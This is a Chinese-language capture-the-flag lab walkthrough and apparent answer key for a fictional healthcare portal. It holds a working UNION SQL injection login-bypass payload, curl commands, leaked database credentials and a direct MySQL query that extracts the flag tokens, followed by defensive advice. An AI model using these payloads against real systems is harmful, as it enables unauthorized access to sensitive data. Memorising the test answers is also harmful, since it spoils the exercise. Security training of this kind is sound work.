# Vertex Healthcare：从 SQL 注入到 Shell

## 场景概述

学员需要测试 Vertex Healthcare 的医疗服务提供方门户。主站看似简单的企业宣传页，但 robots.txt 会暴露位于 `/portal/` 的隐藏登录门户。登录表单的用户名字段存在基于 UNION 的 SQL 注入漏洞，可用于绕过认证。登录后，仪表盘显示第一个评估令牌，并泄露数据库凭据。学员再直接连接后端 MySQL 服务器，提取第二个令牌。

本靶场强调 **SQL 注入**这一 Web 漏洞利用技能。学员必须构造与原查询列结构匹配的 UNION 注入，才能绕过认证。

## 架构

```
┌─────────────┐                    ┌─────────────┐
│    学员      │ ──── HTTP:80 ───▶ │   webapp     │
│ (Kali 虚拟机)│                   │ (Flask 应用) │
│              │                   └──────┬───────┘
│              │                          │ 泄露数据库凭据
│              │                          ▼
│              │ ── MySQL:3306 ──▶ ┌─────────────┐
│              │   (直接访问)      │  dbserver    │
└─────────────┘                    │ (MySQL 8.0)  │
                                   └──────────────┘
```

**Flag 片段：**
- 片段 1（`sql1_un10n`）：通过 SQL 注入登录后显示在仪表盘上。
- 片段 2（`3xtr4ct`）：存放于 MySQL 的 `audit_flags` 表中。

## 解题步骤

### 第 1 步：初步侦察

访问网站：
```bash
curl http://<webapp_ip>/
```

检查 robots.txt：
```bash
curl http://<webapp_ip>/robots.txt
```

输出暴露隐藏路径：
```
Disallow: /portal/
Disallow: /api/internal/
Disallow: /backups/
```

### 第 2 步：发现登录门户

```bash
curl http://<webapp_ip>/portal/
```

页面显示包含用户名和密码字段的登录表单。

### 第 3 步：使用 UNION SQL 注入绕过认证

登录表单向 `/portal/login` 发送 POST 请求。后端查询为：
```sql
SELECT id, username, password, email FROM users WHERE username='$input' AND password='$pass'
```

构造返回自定义行的 UNION 注入。用户名字段输入：
```
' UNION SELECT 1,'admin','Adm1n_V3rt3x#','admin@vertex.com'-- -
```

密码字段输入 `Adm1n_V3rt3x#`（必须与注入行的 password 列一致）：

```bash
curl -s -c cookies.txt -X POST http://<webapp_ip>/portal/login \
    -d "username=' UNION SELECT 1,'admin','Adm1n_V3rt3x#','admin@vertex.com'-- -&password=Adm1n_V3rt3x#" -L
```

注入行的 password 列与提交的密码一致，因此应用会通过身份认证。

### 第 4 步：从仪表盘提取令牌 1

仪表盘显示系统状态，其中包括：

| 组件 | 值 |
|-----------|-------|
| 评估令牌 | `sql1_un10n` |

**令牌 1：** `sql1_un10n`

### 第 5 步：提取数据库凭据

仪表盘的“应用配置”面板显示：
```
DB_HOST=vertex-db
DB_PORT=3306
DB_NAME=vertex_portal
DB_USER=vtx_admin
DB_PASS=Vtx_DB_R00t#
```

### 第 6 步：连接 MySQL 并提取令牌 2

```bash
mysql -h <dbserver_ip> -u vtx_admin -p'Vtx_DB_R00t#' vertex_portal \
    -e "SELECT * FROM audit_flags"
```

输出：
```
+----+---------------------+------------------+
| id | name                | value            |
+----+---------------------+------------------+
|  1 | db_health_check     | healthy_2025Q1   |
|  2 | backup_verification | bkp_verified_0228|
|  3 | assessment          | 3xtr4ct          |
|  4 | schema_version      | v4.1.0_prod      |
+----+---------------------+------------------+
```

**令牌 2：** `3xtr4ct`

### 第 7 步：组合 Flag

```
OCR{sql1_un10n_3xtr4ct}
```

## 常见错误

- **跳过 robots.txt。** 公开页面没有门户链接，应先检查 robots.txt。
- **只注入一列。** UNION 查询的列数必须与原 SELECT 一致，即 id、username、password、email 四列。
- **密码不一致。** 应用会比较返回行中的密码与提交的密码；UNION 注入行必须包含表单中填写的同一密码。
- **使用不适合此处的注入方式。** 这是典型的字符串拼接漏洞，应使用标准 UNION 语法。
- **忽略配置面板。** 仪表盘泄露的数据库凭据是直接访问数据库服务器的关键。
- **使用 vtx_app 而非 vtx_admin。** vtx_app 只对 users 表有 SELECT 权限，无法读取 audit_flags。

## 技术细节

- **Web 服务器：** Python Flask，监听 80 端口，使用 MySQLdb 连接器。
- **数据库：** MySQL 8.0，两个应用用户：vtx_app 权限有限，vtx_admin 具有更广的读取权限。
- **漏洞：** 登录查询使用字符串格式化，存在基于 UNION 的 SQL 注入。
- **漏洞链：** 信息泄露（robots.txt）→ SQL 注入（绕过认证）→ 凭据泄露（仪表盘配置）→ 数据库访问（提取令牌）。

## 防御建议

- 始终使用参数化查询（预处理语句），不要通过字符串格式化构造 SQL。
- 对所有用户输入进行校验和适当处理。
- 使用 Web 应用防火墙（WAF）检测并阻断常见注入模式。
- 数据库账号遵循最小权限原则。
- 不要在网页中展示数据库凭据或连接字符串。
- 使用有访问控制的环境变量管理敏感配置。
- 定期开展代码评审和静态分析，发现注入漏洞。
- robots.txt 只用于搜索引擎管理，不能充当安全机制。
